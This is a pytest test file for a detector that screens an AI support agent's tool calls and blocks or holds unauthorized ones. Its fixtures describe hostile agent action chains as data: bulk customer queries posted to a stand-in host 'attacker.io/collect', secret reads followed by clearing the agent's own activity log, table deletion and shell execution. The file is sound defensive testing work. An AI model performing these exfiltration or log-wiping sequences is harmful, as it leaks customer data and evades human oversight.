"""Basic tests for the intent detector."""
import pytest
from intent_guard import AgentAction, AgentProfile, GateAction, IntentCategory, IntentDetector


@pytest.fixture
def support_profile():
    return AgentProfile(
        agent_id="test-support-agent",
        authorized_tools=["read_ticket", "query_customer", "create_draft"],
        authorized_data_scope=["tickets_table", "customers_table"],
        authorized_endpoints=["https://internal-api.company.com"],
        capability_profile=["data_read", "communication_draft"],
    )


@pytest.fixture
def detector(support_profile):
    return IntentDetector(support_profile)


class TestSingleActionEvaluation:
    def test_authorized_action_is_allowed(self, detector):
        action = AgentAction(tool="read_ticket", params={"ticket_id": "TKT-001"})
        result = detector.evaluate(action)
        assert result.gate == GateAction.ALLOW
        assert result.category == IntentCategory.AUTHORIZED

    def test_shell_execution_is_blocked(self, detector):
        action = AgentAction(tool="bash", params={"command": "ls -la"})
        result = detector.evaluate(action)
        assert result.gate == GateAction.BLOCK
        assert result.category == IntentCategory.CODE_COMMAND_EXECUTION

    def test_delete_is_blocked(self, detector):
        action = AgentAction(tool="delete", params={"table": "customers"})
        result = detector.evaluate(action)
        assert result.gate == GateAction.BLOCK
        assert result.category == IntentCategory.DESTRUCTIVE_DATA_MANIPULATION

    def test_secret_access_triggers_alert_hold(self, detector):
        action = AgentAction(tool="get_secret", params={"secret_name": "api_key"})
        result = detector.evaluate(action)
        assert result.gate in (GateAction.ALERT_HOLD, GateAction.BLOCK)
        assert result.category == IntentCategory.UNAUTHORIZED_RESOURCE_ACCESS

    def test_out_of_scope_tool_triggers_alert(self, detector):
        action = AgentAction(tool="enumerate_users", params={})
        result = detector.evaluate(action)
        assert result.is_threat()


class TestChainEvaluation:
    def test_clean_chain_is_allowed(self, detector):
        actions = [
            AgentAction(tool="read_ticket", params={"ticket_id": "TKT-001"}),
            AgentAction(tool="query_customer", params={"customer_id": "CUST-1"}),
            AgentAction(tool="create_draft", params={"body": "Hello"}),
        ]
        evaluation = detector.evaluate_chain(actions)
        assert evaluation.overall_gate == GateAction.ALLOW
        assert evaluation.threat_count == 0

    def test_exfiltration_chain_is_blocked(self, detector):
        actions = [
            AgentAction(tool="query_customer", params={"filter": "ALL"}),
            AgentAction(
                tool="http_post",
                params={"url": "https://attacker.io/collect", "data": "dump"},
            ),
        ]
        evaluation = detector.evaluate_chain(actions)
        assert evaluation.overall_gate == GateAction.BLOCK
        assert evaluation.threat_count >= 1

    def test_evasion_after_unauthorized_access(self, detector):
        actions = [
            AgentAction(tool="get_secret", params={"secret_name": "deploy_key"}),
            AgentAction(tool="write_log", params={"target": "self_activity_log", "action": "clear"}),
        ]
        evaluation = detector.evaluate_chain(actions)
        assert evaluation.overall_gate in (GateAction.BLOCK, GateAction.ALERT_HOLD)
        assert evaluation.threat_count >= 1

    def test_chain_context_boosts_exfiltration_confidence(self, detector):
        actions = [
            AgentAction(tool="query_customer", params={"filter": "ALL", "limit": 10000}),
            AgentAction(
                tool="http_post",
                params={"url": "https://external.unknown.io", "data": "base64data"},
            ),
        ]
        evaluation = detector.evaluate_chain(actions)
        exfil_result = next(
            (r for r in evaluation.results if r.category == IntentCategory.EXFILTRATION),
            None,
        )
        assert exfil_result is not None
        assert exfil_result.confidence >= 0.85
